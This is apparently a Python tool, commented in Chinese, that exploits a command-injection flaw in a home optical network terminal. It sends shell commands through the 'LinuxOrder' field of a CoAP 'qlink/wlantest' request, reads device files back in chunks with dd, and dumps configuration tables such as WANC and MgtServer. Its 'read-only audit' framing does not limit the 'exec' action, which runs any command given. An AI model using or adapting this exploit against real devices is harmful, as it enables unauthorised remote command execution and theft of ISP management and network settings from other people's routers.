#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""自有光猫只读审计封装：通过 CoAP 注入执行只读命令并回收输出。

安全边界：仅用于你自己拥有或已获明确授权的设备。本脚本默认只做只读查询；
所有写操作（DB set/save）都未封装在此，需由使用者自行明确执行。

用法:
    export ONT_HOST=192.168.1.1
    python3 ont_audit.py exec 'id'
    python3 ont_audit.py exec 'uname -a'
    python3 ont_audit.py db WANC          # 只读查询一张配置表，自动分段读全
    python3 ont_audit.py db MgtServer
    python3 ont_audit.py survey            # 标准只读巡检
"""
import json
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from coapcli import request, raw_payload

RESOURCE = "qlink/wlantest"
FIELD = "LinuxOrder"
SEG = 400  # 每段读取字节数，避开 CoAP 单包 payload 上限


def inject(cmd, timeout=6):
    """注入一条 shell 命令并返回原始输出文本。"""
    payload = json.dumps({FIELD: cmd}).encode()
    r = request("post", RESOURCE, payload, timeout=timeout)
    if r is None:
        return "<NO RESPONSE>"
    return raw_payload(r).strip()


def read_file(path, max_seg=40):
    """把设备上的文件分段读回本地（先写文件，再 dd skip 分段）。"""
    out = []
    for i in range(max_seg):
        chunk = inject(f"/bin/busybox dd if={path} bs={SEG} skip={i} count=1 2>/dev/null")
        if not chunk:
            break
        out.append(chunk)
        if len(chunk) < SEG:
            break
    return "".join(out)


def db_print(table):
    """只读查询配置表：sendcmd 先重定向到 /tmp，再分段读回。"""
    tmp = "/tmp/_audit_" + table
    inject(f"/bin/sendcmd 1 DB p {table} > {tmp} 2>&1")
    time.sleep(0.4)
    return read_file(tmp)


def cmd_exec(command):
    print(inject(command))


def survey():
    checks = [
        ("identity", "id"),
        ("kernel", "uname -a"),
        ("uptime", "/bin/busybox uptime"),
        ("ipv4 route", "/bin/busybox cat /proc/net/route"),
        ("listening udp", "/bin/busybox cat /proc/net/udp"),
        ("processes", "/bin/busybox cat /proc/net/tcp"),
    ]
    for label, command in checks:
        print(f"\n=== {label} ===")
        print(inject(command))
    for table in ("WANC", "MgtServer"):
        print(f"\n=== DB {table} ===")
        print(db_print(table))


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    action = sys.argv[1].lower()
    if action == "exec":
        if len(sys.argv) < 3:
            print("usage: ont_audit.py exec '<command>'")
            sys.exit(1)
        cmd_exec(sys.argv[2])
    elif action == "db":
        if len(sys.argv) < 3:
            print("usage: ont_audit.py db <TableName>")
            sys.exit(1)
        print(db_print(sys.argv[2]))
    elif action == "survey":
        survey()
    else:
        print(f"unknown action: {action}")
        print(__doc__)
        sys.exit(1)


if __name__ == "__main__":
    main()
